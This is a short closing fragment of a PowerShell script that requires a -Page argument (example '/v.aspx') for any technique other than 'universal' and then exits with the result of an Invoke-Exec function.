if ($Technique -ne 'universal' -and -not $Page) {
    Write-Bad ("-Page is required for technique '{0}' (e.g. -Page /v.aspx)" -f $Technique)
    exit 2
}

exit (Invoke-Exec)
